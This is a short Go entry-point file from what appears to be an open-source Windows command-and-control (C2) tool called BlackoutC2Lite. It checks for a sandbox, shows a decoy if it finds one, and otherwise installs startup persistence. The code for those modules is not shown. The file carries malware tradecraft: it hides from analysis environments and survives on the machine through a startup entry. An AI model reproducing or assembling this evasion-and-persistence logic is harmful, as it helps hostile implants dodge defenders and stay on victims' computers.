package main

import (
	"BlackoutC2Lite.windows/Modules/persistence"
	"BlackoutC2Lite.windows/Modules/Stealth/AntiSandbox"

	"fmt"
)

func main() {
	fmt.Println("hi this is open source c2 tool. this is a test.")
	if AntiSandbox.Checksandbox() {
		// yes its little evil .
		fmt.Println("oh...")
		AntiSandbox.Calulator()
	} else {
		persistence.EnableStartup()
	}
}